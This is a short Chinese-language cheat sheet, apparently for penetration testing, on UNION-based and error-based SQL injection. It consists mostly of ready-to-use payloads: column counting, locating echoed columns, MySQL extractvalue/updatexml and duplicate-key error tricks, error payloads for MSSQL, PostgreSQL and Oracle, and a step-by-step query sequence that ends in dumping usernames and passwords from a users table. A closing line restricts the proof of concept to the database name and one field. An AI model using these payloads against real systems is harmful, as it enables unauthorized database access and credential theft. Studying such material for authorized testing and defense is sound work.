# UNION 与报错注入

## 列数与回显位

```text
PARAM=1 ORDER BY 1-- -        逐次加 1，报错前的最后一个数字就是列数
PARAM=-1 UNION SELECT 1,2,3-- -
```

判定回显位的两条硬信号：

- 页面出现 `2`、`3` 这类纯数字（说明该列被渲染）
- 数字换成 `CONCAT('0x',version())` 后该位置出现版本串

字符串列把数字替换为 `NULL` 可避开类型错误；MySQL 里 `-- -` 后的空格必须保留。

## 报错注入（MySQL）

```text
AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))
AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)
```

`extractvalue` 输出上限 32 字符，超长会被截断 —— 用 `SUBSTR` 分段，或用 `AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)` 走重复键报错，一次能带 ~64 字符。

## 其他数据库

| DBMS | 报错手法 |
| --- | --- |
| MSSQL | `AND 1=CONVERT(int,(SELECT @@version))` |
| PostgreSQL | `AND 1=CAST((SELECT version()) AS int)` |
| Oracle | `AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual))` |
| SQLite | 无原生报错回显，走布尔/时间 |

## 提取顺序

```sql
-- 库名
SELECT database();
-- 表名（MySQL）
SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database();
-- 列名
SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users';
-- 数据
SELECT group_concat(username,0x3a,password) FROM users;
```

一次只取一段，用 `LIMIT 0,1` 或 `SUBSTR` 分段，避免超长截断。证明到"能读出库名 + 一张表的一个字段"即可，不整库拖。
